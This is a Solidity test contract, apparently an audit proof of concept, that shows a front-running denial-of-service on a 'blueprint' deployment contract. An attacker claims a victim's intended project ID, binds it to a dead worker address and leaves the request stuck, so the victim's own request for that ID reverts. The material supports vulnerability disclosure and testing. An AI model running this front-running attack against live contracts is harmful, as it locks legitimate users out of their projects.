// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_447_L11b1_r2 is ExhibitHarness {
    address internal attacker = address(0xA77AC);
    address internal victim = address(0xB0B);
    address internal deadWorker = address(0xDEAD);

    function _deployData(bytes32 pid, address worker) internal view returns (bytes memory) {
        return abi.encodeCall(
            blueprint.createProjectIDAndPrivateDeploymentRequest,
            (pid, "proposal", worker, "https://server")
        );
    }

    function exploit() internal override {
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes32 pidBefore = keccak256("victim-project-before");
        bytes32 pidTarget = keccak256("victim-project-target");

        // Legitimate operation before the attack: victim creates a private deployment request.
        vm.prank(victim);
        bool okBefore = _probe("createPrivateDeployment", address(blueprint), _deployData(pidBefore, workerAddress));
        assertTrue(okBefore, "legit op before should succeed");

        // Attacker front-runs victim's intended projectId, binding it to a dead worker.
        vm.prank(attacker);
        bytes32 stuckReq = blueprint.createProjectIDAndPrivateDeploymentRequest(
            pidTarget, "proposal", deadWorker, "https://server"
        );

        // The request is now permanently stuck: assigned to a dead worker in Pickup state.
        (BlueprintCore.Status st, address w) = blueprint.requestDeploymentStatus(stuckReq);
        assertEq(w, deadWorker, "worker should be dead address");
        assertEq(uint256(st), uint256(BlueprintCore.Status.Pickup), "request should be stuck in Pickup");

        // Victim's fresh operation for the same projectId now reverts (projectId already exists).
        vm.prank(victim);
        bool okAfter = _probe("createPrivateDeployment", address(blueprint), _deployData(pidTarget, workerAddress));
        assertFalse(okAfter, "victim op should be blocked");

        _impact("dos_blocked", 1);
    }
}

